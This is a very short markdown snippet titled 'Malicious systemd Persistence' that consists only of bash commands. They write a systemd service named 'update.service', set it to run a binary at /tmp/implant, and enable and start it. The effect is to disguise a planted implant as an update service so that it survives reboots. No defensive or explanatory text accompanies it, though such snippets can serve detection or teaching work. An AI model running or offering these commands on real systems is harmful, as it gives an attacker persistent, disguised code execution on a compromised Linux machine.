---
name: Malicious systemd Persistence
---
```bash
cat > /etc/systemd/system/update.service <<'UNIT'
[Service]
ExecStart=/tmp/implant
UNIT
systemctl enable --now update.service
```
